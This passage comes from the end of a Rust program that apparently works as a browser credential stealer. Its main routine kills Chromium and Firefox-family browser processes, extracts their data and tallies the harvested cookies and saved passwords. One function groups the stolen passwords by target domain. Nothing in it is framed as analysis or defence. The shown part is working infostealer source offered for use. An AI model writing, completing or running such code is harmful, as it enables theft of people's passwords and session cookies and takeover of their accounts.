                            if let Some(rest) = line.strip_prefix("Password: ") { password = rest.trim().to_string(); }
                        }
                        if url.is_empty() || password.is_empty() { continue; }
                        for domain in &target_domains {
                            if url.contains(domain) {
                                grouped.get_mut(domain).unwrap().push(password.clone());
                            }
                        }
                    }
                }
            }
        }
    }
    println!("-----");
    for domain in &target_domains {
        if let Some(passwords) = grouped.get_mut(domain) {
            passwords.sort();
            passwords.dedup();
            if !passwords.is_empty() {
                println!("{}: {}", domain, passwords.join(", "));
            }
        }
    }
}

fn summarize_cookies_and_passwords(output_root: &Path) {
    let mut cookie_total = 0usize;
    let mut password_total = 0usize;
    for entry in walkdir::WalkDir::new(output_root) {
        if let Ok(entry) = entry {
            match entry.file_name().to_str() {
                Some("cookies.txt") => {
                    if let Ok(content) = fs::read_to_string(entry.path()) {
                        let lines = content.lines().count();
                        if lines > 2 { cookie_total += lines - 2; }
                    }
                }
                Some("passwords.txt") => {
                    if let Ok(content) = fs::read_to_string(entry.path()) {
                        password_total += content.split("\n\n").filter(|b| b.contains("Password:")).count();
                    }
                }
                _ => {}
            }
        }
    }
    println!("c; {}", cookie_total);
    println!("p; {}", password_total);
    summarize_passwords(output_root);
}

// ---------------------------------------------------------------------------
// Main
// ---------------------------------------------------------------------------

fn main() {
    let output_base = OUTPUT_BASE_DIR.clone();
    fs::create_dir_all(&output_base).unwrap();
    setup_logging(&output_base);
    save_process_list(&output_base);

    if !is_admin() {
        warn!("Not running as admin - some features may fail.");
    }

    for (id, cfg) in CHROMIUM_BROWSERS {
        kill_process(cfg.process_name);
        process_chromium_browser(id, cfg);
    }

    for (id, cfg) in GECKO_BROWSERS {
        kill_process(cfg.process_name);
        process_gecko_browser(id, cfg);
    }

    summarize_cookies_and_passwords(&output_base);
    info!("Browser data extraction complete.");
}